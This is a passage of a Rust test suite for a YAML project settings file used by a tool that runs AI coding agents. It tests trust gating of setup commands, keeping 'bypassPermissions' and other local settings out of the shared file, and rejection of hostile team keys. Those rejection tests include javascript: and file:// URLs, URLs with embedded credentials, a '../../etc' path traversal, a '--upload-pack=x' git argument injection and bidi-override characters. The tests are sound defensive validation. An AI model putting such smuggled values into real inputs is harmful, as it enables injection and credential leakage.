    );
}

#[test]
fn a_list_the_author_put_at_the_margin_is_written_indented_too() {
    let text = pf::write(
        Some("version: 1\nlaunch:\n- name: a\n  command: b\nworktrees:\n  copy:\n  - x\n"),
        &[
            ("launch", json!([{ "name": "c", "command": "d" }])),
            ("worktrees.copy", json!(["y"])),
        ],
    )
    .unwrap();
    assert_eq!(
        text,
        "version: 1\nlaunch:\n  - name: c\n    command: d\nworktrees:\n  copy:\n    - y\n"
    );
}

#[test]
fn a_list_under_a_key_the_file_lacks_is_indented_as_one_it_replaces() {
    let text = pf::write(
        Some("version: 1\n"),
        &[
            ("launch", json!([{ "name": "c", "command": "d" }])),
            ("worktrees.copy", json!(["y"])),
        ],
    )
    .unwrap();
    assert_eq!(
        text,
        "version: 1\nlaunch:\n  - name: c\n    command: d\nworktrees:\n  copy:\n    - y\n"
    );
}

#[test]
fn a_text_is_quoted_only_where_yaml_needs_it() {
    let copy = [
        ".env*", "", "*.local", "a: b", "a #b", "true", "l'app", "- x", "[x]", "x:",
    ];
    let text = pf::write(None, &[("worktrees.copy", json!(copy))]).unwrap();
    assert!(
        text.contains(
            "  copy:\n    - .env*\n    - ''\n    - '*.local'\n    - 'a: b'\n    - 'a #b'\n    - 'true'\n    - l'app\n    - '- x'\n    - '[x]'\n    - 'x:'\n"
        ),
        "{text}"
    );
    // An empty item is written (`''`) but read as no item at all, as the reader always did.
    let back: Vec<&str> = copy.into_iter().filter(|s| !s.is_empty()).collect();
    assert_eq!(read(&text).values["worktrees.copy"], json!(back));
}

/// The repository's own `.escouade.yml` is what Escouade writes: writing its values back over it
/// changes nothing, and they read as they did.
#[test]
fn the_repository_s_file_is_what_escouade_writes_back() {
    let text = include_str!("../../.escouade.yml");
    let r = read(text);
    assert!(r.warnings.is_empty(), "{:?}", r.warnings);
    let values: Vec<(&str, Value)> = pf::KEYS
        .iter()
        .filter_map(|k| r.values.get(k.path).map(|v| (k.path, v.clone())))
        .collect();
    assert!(values.len() > 10);
    assert_eq!(pf::write(Some(text), &values).unwrap(), text);
}

#[test]
fn writing_over_a_file_keeps_its_comments_and_the_keys_it_does_not_know() {
    let existing = "# Our team's settings\nversion: 1\nworktrees:\n  # always isolated\n  per_agent: true\n  shiny_new: 3\nboard:\n  merge_strategy: squash # we like it flat\n";
    let text = pf::write(
        Some(existing),
        &[
            ("board.merge_strategy", json!("rebase")),
            ("board.draft_pr", json!(true)),
            ("git.commit_mode", json!("direct")),
        ],
    )
    .unwrap();
    for kept in [
        "# Our team's settings",
        "# always isolated",
        "shiny_new: 3",
        "per_agent: true",
    ] {
        assert!(text.contains(kept), "{kept} lost:\n{text}");
    }
    let r = read(&text);
    assert_eq!(r.values["board.merge_strategy"], json!("rebase"));
    assert_eq!(r.values["board.draft_pr"], json!(true));
    assert_eq!(r.values["git.commit_mode"], json!("direct"));
    // No schema line added to a file that had none: it is the team's.
    assert!(!text.contains("yaml-language-server"));
}

#[test]
fn a_file_of_a_newer_version_or_unreadable_is_not_written_over() {
    assert!(pf::write(Some("version: 9\n"), &[("board.draft_pr", json!(true))]).is_err());
    assert!(pf::write(Some("a: [\n"), &[("board.draft_pr", json!(true))]).is_err());
}

/// « Projet privé » (ESC-163): read, applied, written; a file may make a project private, never
/// public again on a machine where it is: `private: false` is then kept apart, and said.
#[test]
fn private_is_a_key_the_file_may_turn_on_never_off() {
    let k = pf::key_of("private").unwrap();
    assert_eq!(k.kind, pf::Kind::Bool);
    let mut p = project();
    pf::apply(&mut p, &read("version: 1\nprivate: true\n"));
    assert!(p.private);
    assert_eq!(pf::get(&p, "private"), json!(true));
    let text = pf::write(None, &[("private", json!(true))]).unwrap();
    assert!(text.ends_with("version: 1\nprivate: true\n"), "{text}");

    // The file says false while the project is private here: it stays private, the key local.
    let r = read("version: 1\nprivate: false\nboard:\n  draft_pr: true\n");
    pf::apply(&mut p, &r);
    assert!(p.private);
    assert!(p.board.draft, "the rest of the file applies");
    assert_eq!(p.shared.local, ["private"]);
    let file = p.shared.file.clone().unwrap();
    assert!(
        file.warnings
            .iter()
            .any(|w| w.text.contains("private: false")),
        "{:?}",
        file.warnings
    );
    // Unticked by hand, then given back to the file: it applies, public as the file says.
    p.private = false;
    p.shared.local.clear();
    pf::apply(&mut p, &r);
    assert!(!p.private);
    assert!(p.shared.local.is_empty());
    // A project not private takes `false` as it is, and `true` makes it private.
    pf::apply(&mut p, &read("version: 1\nprivate: true\n"));
    assert!(p.private);
}

/// The model, effort and mode of the tickets' agents (ESC-163): read, applied, written; an effort
/// it does not know is told, and `bypassPermissions` never comes from the file nor goes into it.
#[test]
fn the_tickets_agents_model_effort_and_mode_are_keys_of_the_file() {
    let mut p = project();
    let r = read("version: 1\nboard:\n  model: sonnet\n  effort: xhigh\n  mode: acceptEdits\n");
    assert!(r.warnings.is_empty(), "{:?}", r.warnings);
    pf::apply(&mut p, &r);
    assert_eq!(
        (&*p.board.model, &*p.board.effort, &*p.board.mode),
        ("sonnet", "xhigh", "acceptEdits")
    );
    // Empty is the account's, read and written as such.
    let r = read("version: 1\nboard:\n  model: ''\n  effort:\n  mode: ''\n");
    assert!(r.warnings.is_empty(), "{:?}", r.warnings);
    pf::apply(&mut p, &r);
    assert_eq!(
        (&*p.board.model, &*p.board.effort, &*p.board.mode),
        ("", "", "")
    );

    let r = read("version: 1\nboard:\n  effort: huge\n  mode: bypassPermissions\n");
    assert!(r.values.is_empty(), "{:?}", r.values);
    assert_eq!(lines(&r.warnings), [Some(3), Some(4)]);
    assert!(
        r.warnings[0]
            .text
            .contains("low, medium, high, xhigh, max)"),
        "{}",
        r.warnings[0].text
    );
    assert!(
        r.warnings[1]
            .text
            .contains("bypassPermissions ne se partage pas"),
        "{}",
        r.warnings[1].text
    );

    // Exported: the mode `bypassPermissions` stays on this machine, the rest is written.
    p.board.model = "opus".into();
    p.board.mode = "bypassPermissions".into();
    let values = pf::export_values(&p);
    assert!(values.iter().all(|(k, _)| *k != "board.mode"));
    let text = pf::write(None, &values).unwrap();
    assert!(text.contains("  model: opus\n  effort: ''\n"), "{text}");
    assert!(!text.contains("mode: bypassPermissions"), "{text}");
}

/// What is a person's or a machine's never goes into the file (ESC-163): the account, the accounts
/// reserved to a private project, Remote Control, the agents in parallel, the autopilot, the
/// tickets' key and number, the name, the color, the tile's letters and logo (ESC-167), its label
/// (ESC-168).
#[test]
fn nothing_of_one_machine_or_person_is_exported() {
    let mut p = full_project();
    p.account = "acc-1".into();
    p.remote_control = true;
    p.shared_on_limit = true;
    p.board.max_parallel = 5;
    p.board.autopilot = false;
    p.board.prefix = "ZED".into();
    p.board.next_number = 42;
    p.color = "#ff0000".into();
    p.tile_letters = "QZX".into();
    p.logo = "logo-abc.png".into();
    p.tile_label = true;
    p.tile_label_text = "Courte".into();
    let text = pf::write(None, &pf::export_values(&p)).unwrap();
    for local in [
        "account",
        "remote",
        "shared_on_limit",
        "parallel",
        "autopilot",
        "ZED",
        "42",
        "next_number",
        "#ff0000",
        "name: app",
        "QZX",
        "logo",
        "tile",
        "Courte",
        "label",
    ] {
        assert!(!text.contains(local), "{local} in\n{text}");
    }
    // The shared ones are.
    for shared in [
        "private: true",
        "  model: opus",
        "  effort: high",
        "  mode: plan",
    ] {
        assert!(text.contains(shared), "{shared} not in\n{text}");
    }
    // No key of `KEYS` names a field of one machine.
    for k in pf::KEYS {
        assert!(
            k.path != "board.prefix"
                && ![
                    "account",
                    "remote",
                    "parallel",
                    "autopilot",
                    "number",
                    "shared_on_limit",
                    "logo",
                    "tile"
                ]
                .iter()
                .any(|l| k.path.contains(l)),
            "{}",
            k.path
        );
    }
}

/// The new keys set in the window are kept on this machine, as the others (« Réglage local »).
#[test]
fn the_new_keys_set_in_the_window_are_kept_on_this_machine() {
    let mut p = project();
    pf::apply(
        &mut p,
        &read("version: 1\nprivate: true\nboard:\n  model: opus\n  effort: high\n  mode: plan\n"),
    );
    let before = p.clone();
    p.board.model = "sonnet".into();
    p.board.effort = "low".into();
    p.board.mode = "bypassPermissions".into();
    let mut kept = pf::keep_local(&before, &mut p);
    kept.sort();
    assert_eq!(kept, ["board.effort", "board.mode", "board.model"]);
    // Unticked in the window: kept too.
    let before = p.clone();
    p.private = false;
    assert_eq!(pf::keep_local(&before, &mut p), ["private"]);
}

#[test]
fn the_fingerprint_follows_the_commands() {
    let a: BTreeMap<String, Value> = [("launch".to_string(), json!([{ "command": "a" }]))].into();
    let b: BTreeMap<String, Value> = [("launch".to_string(), json!([{ "command": "b" }]))].into();
    assert_eq!(pf::fingerprint(&a), pf::fingerprint(&a.clone()));
    assert_ne!(pf::fingerprint(&a), pf::fingerprint(&b));
}

/// The schema the repository publishes (`schemas/escouade.schema.json`, served by the site) is the
/// one the keys make: `ESCOUADE_WRITE_SCHEMA=1` writes it again.
#[test]
fn the_published_schema_is_up_to_date() {
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("..");
    let made = serde_json::to_string_pretty(&pf::schema()).unwrap() + "\n";
    let files = [
        root.join("schemas/escouade.schema.json"),
        root.join("website/public/schemas/escouade.schema.json"),
    ];
    if std::env::var_os("ESCOUADE_WRITE_SCHEMA").is_some() {
        for f in &files {
            std::fs::create_dir_all(f.parent().unwrap()).unwrap();
            std::fs::write(f, &made).unwrap();
        }
    }
    // Compared as JSON: Prettier lays the files out its own way (`npm run format` after writing).
    for f in &files {
        let published: Value =
            serde_json::from_str(&std::fs::read_to_string(f).unwrap_or_default())
                .unwrap_or_default();
        assert_eq!(
            published,
            pf::schema(),
            "{} is not the schema of the keys: run the test with ESCOUADE_WRITE_SCHEMA=1",
            f.display()
        );
    }
    // Every key is in it, at its place.
    let s = pf::schema();
    for k in pf::KEYS {
        let at = match k.path.split_once('.') {
            Some((g, n)) => &s["properties"][g]["properties"][n],
            None => &s["properties"][k.path],
        };
        assert!(at.is_object(), "{} missing", k.path);
    }
}

// ---------- in the app ----------

use crate::core_tests::{harness, repo, Harness};
use std::path::Path;

const SHARED: &str = "\
version: 1
worktrees:
  per_agent: true
  setup:
    - node -e \"require('fs').writeFileSync('ran.txt', 'yes')\"
git:
  agent_branch_prefix: team/
board:
  merge_strategy: rebase
  draft_pr: true
";

fn toasts(h: &Harness) -> Vec<String> {
    h.events
        .lock()
        .iter()
        .filter(|e| e["type"] == "toast")
        .map(|e| e["text"].as_str().unwrap_or_default().to_string())
        .collect()
}

async fn shared_project(h: &Harness, text: &str) -> (Project, std::path::PathBuf) {
    let r = repo(&h.dir);
    std::fs::write(r.join(pf::FILE), text).unwrap();
    let p = h
        .core
        .create_project(&r.to_string_lossy(), "demo", "", false, None, true)
        .await
        .unwrap();
    (p, r)
}

/// The agent's worktree, once its agent runs (its setup over, if it had one).
async fn agent_worktree(h: &Harness, project_id: &str) -> std::path::PathBuf {
    let id = h.core.create_agent(project_id, None).await.unwrap().meta.id;
    // Started, its worktree made (at the start, when it waits for a first message: ESC-156).
    h.core.ensure_process(&id).await.unwrap();
    h.wait("agent started", |h| h.alive(&id)).await;
    std::path::PathBuf::from(h.agent(&id).worktree.unwrap().path)
}

#[tokio::test]
async fn a_project_added_with_a_file_is_set_up_by_it_its_commands_run_once_trusted() {
    let h = harness("pf-open");
    let (p, _r) = shared_project(&h, SHARED).await;
    // Set up by the file, though added without worktrees, and said.
    assert!(p.worktree_per_agent);
    assert_eq!(p.agent_branch_prefix, "team/");
    assert_eq!(p.board.strategy, "rebase");
    assert!(p.board.draft);
    assert!(
        toasts(&h).iter().any(|t| t.contains(pf::FILE)),
        "{:?}",
        toasts(&h)
    );
    // Its setup waits for the user: none in the project.
    assert!(p.worktree_setup.is_empty());
    let pending = p.shared.file.as_ref().unwrap().pending.clone().unwrap();
    assert!(pending.commands.contains_key("worktrees.setup"));
    // Saved with it: a project read again from its state knows what was kept and trusted.
    assert_eq!(h.core.project(&p.id).unwrap().board.strategy, "rebase");

    // An agent's worktree: the file's branch prefix, and nothing of its setup ran.
    let wt = agent_worktree(&h, &p.id).await;
    assert!(crate::core_tests::git(&wt, &["branch", "--show-current"]).starts_with("team/"));
    assert!(!wt.join("ran.txt").exists());

    // Trusted only as read: other commands are refused.
    assert!(h.core.trust_shared(&p.id, "something-else").is_err());
    let p = h.core.trust_shared(&p.id, &pending.hash).unwrap();
    assert_eq!(p.worktree_setup.len(), 1);
    assert!(p.shared.file.as_ref().unwrap().pending.is_none());
    let wt = agent_worktree(&h, &p.id).await;
    assert_eq!(std::fs::read_to_string(wt.join("ran.txt")).unwrap(), "yes");
}

#[tokio::test]
async fn the_file_changed_is_read_again_its_new_commands_asked_again() {
    let h = harness("pf-again");
    let (p, r) = shared_project(&h, SHARED).await;
    let hash = p.shared.file.unwrap().pending.unwrap().hash;
    h.core.trust_shared(&p.id, &hash).unwrap();
    // Read again as the file is: nothing happens.
    assert!(h.core.read_shared(&p.id, false).is_none());

    // A pull changes it: the strategy follows; the new setup waits, the trusted one stays.
    let changed = SHARED
        .replace("rebase", "merge")
        .replace("'yes'", "'other'");
    std::fs::write(r.join(pf::FILE), changed).unwrap();
    h.events.lock().clear();
    let p = h.core.read_shared(&p.id, false).unwrap();
    assert_eq!(p.board.strategy, "merge");
    assert!(p.worktree_setup[0].command.contains("'yes'"));
    let pending = p.shared.file.unwrap().pending.unwrap();
    assert_ne!(pending.hash, hash);
    let said = toasts(&h);
    assert_eq!(said.len(), 2, "{said:?}");

    // The folder watched reads it by itself.
    std::fs::write(r.join(pf::FILE), SHARED.replace("rebase", "squash")).unwrap();
    h.core.compute_git(&p.id).await;
    assert_eq!(h.core.project(&p.id).unwrap().board.strategy, "squash");

    // Gone: the project keeps its settings, the file no longer marks them.
    std::fs::remove_file(r.join(pf::FILE)).unwrap();
    let p = h.core.read_shared(&p.id, false).unwrap();
    assert!(p.shared.file.is_none());
    assert_eq!(p.board.strategy, "squash");
}

/// ESC-309: `workflows.enabled: false` in the file of a project shared, read as it opens or pulled:
/// nothing read nor written of its workflows.
#[tokio::test(flavor = "multi_thread")]
async fn a_shared_file_without_workflows_stops_their_reading_and_writing() {
    let h = harness("pf-no-workflows");
    let (p, r) = shared_project(
        &h,
        "version: 1
workflows:
  enabled: false
",
    )
    .await;
    let cmds = r.join(".claude/commands");
    std::fs::create_dir_all(&cmds).unwrap();
    std::fs::write(
        cmds.join("one.md"),
        "Do one, then /two.
",
    )
    .unwrap();
    std::fs::write(
        cmds.join("two.md"),
        "Do two.
",
    )
    .unwrap();
    assert!(!h.core.project(&p.id).unwrap().workflows_enabled);
    let scan = h.core.refresh_workflows(&p.id, true).await.unwrap();
    assert!(scan.off && scan.workflows.is_empty());
    assert!(!r.join(".escouade/workflows").exists());
    // A pull takes it out: read and written again.
    std::fs::write(
        r.join(pf::FILE),
        "version: 1
",
    )
    .unwrap();
    std::fs::write(
        r.join(pf::FILE),
        "version: 1
workflows:
  enabled: true
",
    )
    .unwrap();
    h.core.read_shared(&p.id, false).unwrap();
    let scan = h.core.refresh_workflows(&p.id, false).await.unwrap();
    assert!(!scan.off);
    assert_eq!(scan.workflows.len(), 1);
    assert!(r.join(".escouade/workflows").is_dir());
}

#[tokio::test]
async fn a_setting_set_in_the_window_goes_before_the_file_until_written_into_it() {
    let h = harness("pf-local");
    let (p, r) = shared_project(&h, SHARED).await;
    // The window sets the strategy and a setting the file leaves alone.
    let board = BoardSettings {
        strategy: "squash".into(),
        cleanup: false,
        ..p.board.clone()
    };
    let p = h.core.board_set(&p.id, board).unwrap();
    assert_eq!(p.shared.local, ["board.merge_strategy"]);
    assert!(toasts(&h).iter().any(|t| t.contains(pf::FILE)));
    h.core
        .update_project(Project {
            agent_branch_prefix: "mine/".into(),
            ..h.core.project(&p.id).unwrap()
        })
        .unwrap();
    let p = h.core.project(&p.id).unwrap();
    assert_eq!(
        p.shared.local,
        ["board.merge_strategy", "git.agent_branch_prefix"]
    );

    // The file changes them: this machine's values go first.
    std::fs::write(
        r.join(pf::FILE),
        SHARED
            .replace("rebase", "merge")
            .replace("team/", "crew/")
            .replace("draft_pr: true", "draft_pr: false"),
    )
    .unwrap();
    let p = h.core.read_shared(&p.id, false).unwrap();
    assert_eq!(p.board.strategy, "squash");
    assert_eq!(p.agent_branch_prefix, "mine/");
    assert!(!p.board.draft);

    // « Écrire dans .escouade.yml »: the file takes it, nothing is apart any more.
    let p = h
        .core
        .write_shared(&p.id, Some(vec!["board.merge_strategy".into()]))
        .unwrap();
    assert_eq!(p.shared.local, ["git.agent_branch_prefix"]);
    let text = std::fs::read_to_string(r.join(pf::FILE)).unwrap();
    assert!(text.contains("merge_strategy: squash"), "{text}");
    assert!(text.contains("crew/"), "{text}");
    // « Reprendre la valeur du fichier »: the file's prefix again.
    let p = h
        .core
        .unkeep_shared(&p.id, "git.agent_branch_prefix")
        .unwrap();
    assert!(p.shared.local.is_empty());
    assert_eq!(p.agent_branch_prefix, "crew/");
}

/// The tickets' agents set in the window over the file's (ESC-163): kept on this machine, written
/// into the file but `bypassPermissions`, which stays this machine's; the agents in parallel and
/// the autopilot are no business of the file.
#[tokio::test]
async fn the_tickets_agents_set_in_the_window_are_written_but_bypass_permissions() {
    let h = harness("pf-agents");
    let (p, r) = shared_project(
        &h,
        "version: 1\nprivate: true\nboard:\n  model: opus\n  mode: plan\n",
    )
    .await;
    // A cloned repository: its mode waits for the trust (ESC-933).
    assert_eq!(p.board.mode, "");
    let p = h.core.trust_repo(&p.id, true).unwrap();
    assert!(p.private);
    assert_eq!((&*p.board.model, &*p.board.mode), ("opus", "plan"));
    let board = BoardSettings {
        model: "sonnet".into(),
        mode: "bypassPermissions".into(),
        max_parallel: 4,
        autopilot: false,
        ..p.board.clone()
    };
    let p = h.core.board_set(&p.id, board).unwrap();
    let mut local = p.shared.local.clone();
    local.sort();
    assert_eq!(local, ["board.mode", "board.model"]);
    let p = h.core.write_shared(&p.id, Some(local.clone())).unwrap();
    assert_eq!(p.shared.local, ["board.mode"]);
    assert_eq!(p.board.mode, "bypassPermissions");
    let text = std::fs::read_to_string(r.join(pf::FILE)).unwrap();
    assert!(text.contains("model: sonnet"), "{text}");
    assert!(text.contains("mode: plan"), "{text}");
    // Exported whole: the same.
    let p = h.core.write_shared(&p.id, None).unwrap();
    assert_eq!(p.board.mode, "bypassPermissions");
    let text = std::fs::read_to_string(r.join(pf::FILE)).unwrap();
    assert!(!text.contains("bypass"), "{text}");
    assert!(
        !text.contains("parallel") && !text.contains("autopilot"),
        "{text}"
    );
    assert!(text.contains("private: true"), "{text}");
}

#[tokio::test]
async fn exported_the_project_s_settings_make_its_file_its_commands_trusted() {
    let h = harness("pf-export");
    let (p, r) = h.project(true).await;
    h.core
        .update_project(Project {
            worktree_setup: vec![crate::core_tests::wt_step("npm ci", "")],
            run_commands: vec![RunCommand {
                id: "r".into(),
                name: "web".into(),
                command: "npm run dev".into(),
                shell: String::new(),
                cwd: String::new(),
                ..Default::default()
            }],
            ..h.core.project(&p.id).unwrap()
        })
        .unwrap();
    let p = h.core.write_shared(&p.id, None).unwrap();
    let text = std::fs::read_to_string(Path::new(&r).join(pf::FILE)).unwrap();
    assert!(
        text.starts_with("# yaml-language-server: $schema="),
        "{text}"
    );
    let back = pf::read(&text).unwrap();
    assert!(back.warnings.is_empty(), "{:?}", back.warnings);
    assert_eq!(back.values["worktrees.per_agent"], json!(true));
    assert_eq!(back.values["launch"][0]["command"], json!("npm run dev"));
    // Its own commands: nothing to approve, nothing kept apart.
    let file = p.shared.file.unwrap();
    assert!(file.pending.is_none());
    // No target branch yet, no page of one's own, and none of the file's own keys (`plugins.*`).
    let own = pf::KEYS.iter().filter(|k| k.file_only).count();
    assert_eq!(
        file.keys.len(),
        pf::KEYS.len() - 2 - own,
        "no target branch yet"
    );
    assert!(p.shared.local.is_empty());
    assert_eq!(p.run_commands[0].id, "r");
}

#[tokio::test]
async fn the_assistant_s_preview_has_the_file_s_settings_but_never_its_commands() {
    let h = harness("pf-preview");
    let r = repo(&h.dir);
    assert!(pf::preview(&r.to_string_lossy()).is_none());
    std::fs::write(r.join(pf::FILE), SHARED).unwrap();
    let p = pf::preview(&format!("{}/", r.to_string_lossy())).unwrap();
    assert!(p.worktree_per_agent);
    assert!(p.worktree_setup.is_empty());
    assert!(p.shared.file.unwrap().pending.is_some());
}

#[tokio::test]
async fn an_unreadable_file_changes_nothing_and_says_why() {
    let h = harness("pf-broken");
    let (p, _r) = shared_project(&h, "worktrees:\n  per_agent: [true\n").await;
    assert!(!p.worktree_per_agent);
    let file = p.shared.file.unwrap();
    assert!(file.error.is_some());
    assert!(toasts(&h).iter().any(|t| t.contains(pf::FILE)));
}

/// The forms the site's page gives (website/content/docs/*/escouade-yml.md).
#[test]
fn the_forms_the_documentation_gives_are_read_as_it_says() {
    let r = read(
        "worktrees:\n  copy: config/local.json\n  setup: npm ci\n  teardown: [docker compose down]\nboard:\n  target_branch: ~\n  test_command: ''\n  draft_pr: True\nbord:\n  x: 1\nlaunch:\n  - command: npm run docs\n  - npm start\n",
    );
    assert_eq!(r.values["worktrees.copy"], json!(["config/local.json"]));
    assert_eq!(
        r.values["worktrees.setup"],
        json!([{ "command": "npm ci", "shell": "", "cwd": "" }])
    );
    assert_eq!(
        r.values["worktrees.teardown"],
        json!([{ "command": "docker compose down", "shell": "", "cwd": "" }])
    );
    assert_eq!(r.values["board.target_branch"], json!(""));
    assert_eq!(r.values["board.test_command"], json!(""));
    assert_eq!(r.values["board.draft_pr"], json!(true));
    // A launch command without a name is named by its command; one in short form is refused.
    assert_eq!(
        r.values["launch"],
        json!([{ "name": "npm run docs", "command": "npm run docs", "shell": "", "cwd": "" }])
    );
    // No version: said; the unknown group proposes the known one; the short launch item is told.
    assert_eq!(lines(&r.warnings), vec![None, Some(9), Some(13)]);
    assert!(r.warnings[1].text.contains("board"), "{:?}", r.warnings);
    assert_eq!(
        read("worktrees:\n  copy: ['*.local']\n").values["worktrees.copy"],
        json!(["*.local"])
    );
    // A single launch command, without a list, is a list of one.
    assert_eq!(
        read("launch:\n  name: web\n  command: npm run dev\n").values["launch"],
        json!([{ "name": "web", "command": "npm run dev", "shell": "", "cwd": "" }])
    );
}

/// A project added with a file that proposes plugins (PLG-14): said at its opening, nothing
/// installed; the settings it gives a plugin are the core's answer to the plugins' runtime.
#[tokio::test]
async fn a_project_that_proposes_plugins_says_so_at_its_opening_and_installs_nothing() {
    use crate::plugins::events::Place;
    let h = harness("pf-plugins");
    let (p, _r) = shared_project(
        &h,
        "version: 1\nplugins:\n  recommended: [dev.exemple.slack, dev.exemple.team-rules]\n  dev.exemple.slack:\n    channel: '#equipe'\n",
    )
    .await;
    let said = toasts(&h);
    assert!(
        said.iter()
            .any(|t| t.contains("demo") && t.contains("2 plugins")),
        "{said:?}"
    );
    // Nothing installed: only the workspace of the tests (isola, INT-14) is there.
    assert!(h
        .core
        .plugins
        .list(crate::i18n::Lang::En)
        .iter()
        .all(|v| v.origin == crate::plugins::Origin::Workspace));
    let (private, settings) = h.core.project_plugin(&p.id, "dev.exemple.slack").unwrap();
    assert!(!private);
    assert_eq!(Value::Object(settings), json!({ "channel": "#equipe" }));
    let (_, none) = h
        .core
        .project_plugin(&p.id, "dev.exemple.team-rules")
        .unwrap();
    assert!(none.is_empty());
    assert!(h.core.project_plugin("gone", "dev.exemple.slack").is_none());
}

/// The index of the code's symbols is gone (ESC-310): a file that still sets it is read all the
/// same, the key left out without a warning, and no file written sets it.
#[test]
fn a_file_with_the_key_of_the_retired_index_is_read_without_a_warning() {
    for text in [
        "version: 1\ncode_index: true\nworktrees:\n  dir: wt\n",
        "version: 1\ncodeIndex:\n  enabled: true\nworktrees:\n  dir: wt\n",
    ] {
        let r = read(text);
        assert_eq!(r.values["worktrees.dir"], json!("wt"));
        assert_eq!(r.values.len(), 1);
        assert!(r.warnings.is_empty(), "{:?}", r.warnings);
    }
    assert!(pf::KEYS
        .iter()
        .all(|k| !pf::RETIRED.iter().any(|r| k.path.starts_with(r))));
    let schema = pf::schema().to_string();
    assert!(!schema.contains("code_index") && !schema.contains("codeIndex"));
}

#[test]
fn writing_the_file_again_takes_the_key_of_the_retired_index_away() {
    let existing = "version: 1\n# ours\ncode_index: true\nworktrees:\n  dir: wt\n";
    let out = pf::write(Some(existing), &[("worktrees.per_agent", json!(true))]).unwrap();
    assert!(!out.contains("code_index"), "{out}");
    assert!(out.contains("# ours") && out.contains("dir: wt") && out.contains("per_agent: true"));
    let all = pf::export_values(&project());
    assert!(all.iter().all(|(k, _)| !k.contains("index")));
}

// === The key `team` (TS-7): from the repository, so never trusted ===

fn hint_of(text: &str) -> (Option<crate::projectfile::TeamHint>, Vec<Warning>) {
    let r = pf::read(text).unwrap();
    let mut p = project();
    pf::apply(&mut p, &r);
    let mut warnings = Vec::new();
    let hint = match pf::team_hint(&r.values) {
        Ok(h) => h,
        Err(w) => {
            warnings.push(Warning {
                line: None,
                text: w,
            });
            None
        }
    };
    (hint, warnings)
}

const TEAM_ID: &str = "0123456789abcdef0123456789abcdef";

#[test]
fn the_key_team_names_a_team_and_is_never_applied() {
    let text = format!(
        "version: 1\nteam:\n  server: https://team.acme.fr\n  id: {TEAM_ID}\n  project: {}\n  name: Acme\n",
        "f".repeat(32)
    );
    let r = pf::read(&text).unwrap();
    assert!(r.warnings.is_empty(), "{:?}", r.warnings);
    let mut p = project();
    let before = p.clone();
    pf::apply(&mut p, &r);
    p.shared = before.shared.clone();
    assert_eq!(
        serde_json::to_value(&p).unwrap(),
        serde_json::to_value(&before).unwrap(),
        "the file's alone: nothing of the project changes"
    );
    let (hint, _) = hint_of(&text);
    let h = hint.unwrap();
    assert_eq!(
        (
            h.server.as_str(),
            h.host.as_str(),
            h.team.as_str(),
            h.name.as_str()
        ),
        ("https://team.acme.fr", "team.acme.fr", TEAM_ID, "Acme")
    );
    assert_eq!(h.project.as_deref(), Some("f".repeat(32).as_str()));
    // No key: no band.
    assert_eq!(hint_of("version: 1\n").0, None);
}

#[test]
fn a_hostile_address_shows_no_band() {
    for server in [
        "file:///c/team",
        "http://team.acme.fr",
        "https://user:secret@team.acme.fr",
        "https://ghp_token@team.acme.fr",
        "https://team.acme.fr/join/abc",
        "https://team.acme.fr/?next=evil",
        "https://team.acme.fr/#s=secret",
        "javascript:alert(1)",
        "ssh://team.acme.fr",
        "",
    ] {
        let text =
            format!("version: 1\nteam:\n  server: \"{server}\"\n  id: {TEAM_ID}\n  name: Acme\n");
        let (hint, warnings) = hint_of(&text);
        assert!(hint.is_none(), "{server} is refused");
        assert!(!warnings.is_empty(), "{server}: said");
    }
    // http on this machine only (a server under test); its host is what the band names.
    let (hint, _) = hint_of(&format!(
        "version: 1\nteam:\n  server: http://127.0.0.1:4158\n  id: {TEAM_ID}\n"
    ));
    let h = hint.unwrap();
    assert_eq!(h.server, "http://127.0.0.1:4158");
    assert_eq!(h.name, "127.0.0.1:4158", "no name: its host");
    // A host of other letters is shown as the address it is (punycode), never as the letters it imitates.
    let (hint, _) = hint_of(&format!(
        "version: 1\nteam:\n  server: https://tеam.acme.fr\n  id: {TEAM_ID}\n"
    ));
    assert!(hint.unwrap().host.starts_with("xn--"));
}

#[test]
fn a_hostile_id_shows_no_band() {
    for id in ["", "acme", "../../etc", &"g".repeat(32), &"a".repeat(33)] {
        let text = format!("version: 1\nteam:\n  server: https://team.acme.fr\n  id: \"{id}\"\n");
        assert!(hint_of(&text).0.is_none(), "{id}");
    }
    let text = format!(
        "version: 1\nteam:\n  server: https://team.acme.fr\n  id: {TEAM_ID}\n  project: \"--upload-pack=x\"\n"
    );
    assert!(hint_of(&text).0.is_none());
}

#[test]
fn a_hostile_name_is_cleaned() {
    // A direction override would show « Acme » reversed over the rest; control characters, a new line, a zero width.
    let raw = "Ac\u{202E}me\u{200B} \u{0007}Corp\u{2066}\n\tsupport\u{FEFF}";
    assert_eq!(pf::clean_team_name(raw), "Acme Corp support");
    let long = "A".repeat(500);
    let cleaned = pf::clean_team_name(&long);
    assert_eq!(cleaned.chars().count(), 60);
    assert!(cleaned.ends_with('…'));
    let text = format!(
        "version: 1\nteam:\n  server: https://team.acme.fr\n  id: {TEAM_ID}\n  name: \"Acme\\u202Eevil\"\n"
    );
    assert_eq!(hint_of(&text).0.unwrap().name, "Acmeevil");
}

#[test]
fn the_band_follows_the_file_from_one_reading_to_the_next() {
    // The fingerprint « Ne plus proposer » keeps: another server or another team is another band.
    let of = |server: &str, id: &str| {
        hint_of(&format!(
            "version: 1\nteam:\n  server: {server}\n  id: {id}\n"
        ))
        .0
        .unwrap()
        .fingerprint
    };
    let a = of("https://team.acme.fr", TEAM_ID);
    assert_eq!(a, of("https://team.acme.fr", TEAM_ID));
    assert_ne!(a, of("https://team.evil.fr", TEAM_ID));
    assert_ne!(a, of("https://team.acme.fr", &"1".repeat(32)));
}

#[test]
fn the_key_team_is_written_over_the_file_and_taken_out() {
    let existing = "# Nos réglages\nversion: 1\nboard:\n  autopilot: true\n";
    let key = pf::TeamKey {
        server: "https://team.acme.fr".into(),
        id: TEAM_ID.into(),
        project: Some("f".repeat(32)),
        name: "Acme\u{202E}".into(),
    };
    let text = pf::write_team(Some(existing), Some(&key)).unwrap();
    assert!(text.starts_with("# Nos réglages"), "{text}");
    assert!(text.contains("autopilot: true"));
    let h = hint_of(&text).0.unwrap();
    assert_eq!((h.team.as_str(), h.name.as_str()), (TEAM_ID, "Acme"));
    // Again without a project of the list: its id goes.
    let text = pf::write_team(
        Some(&text),
        Some(&pf::TeamKey {
            project: None,
            ..key.clone()
        }),
    )
    .unwrap();
    assert_eq!(hint_of(&text).0.unwrap().project, None);
    // Taken out: the rest stays.
    let text = pf::write_team(Some(&text), None).unwrap();
    assert!(hint_of(&text).0.is_none());
    assert!(text.contains("autopilot: true"));
    // A new file.
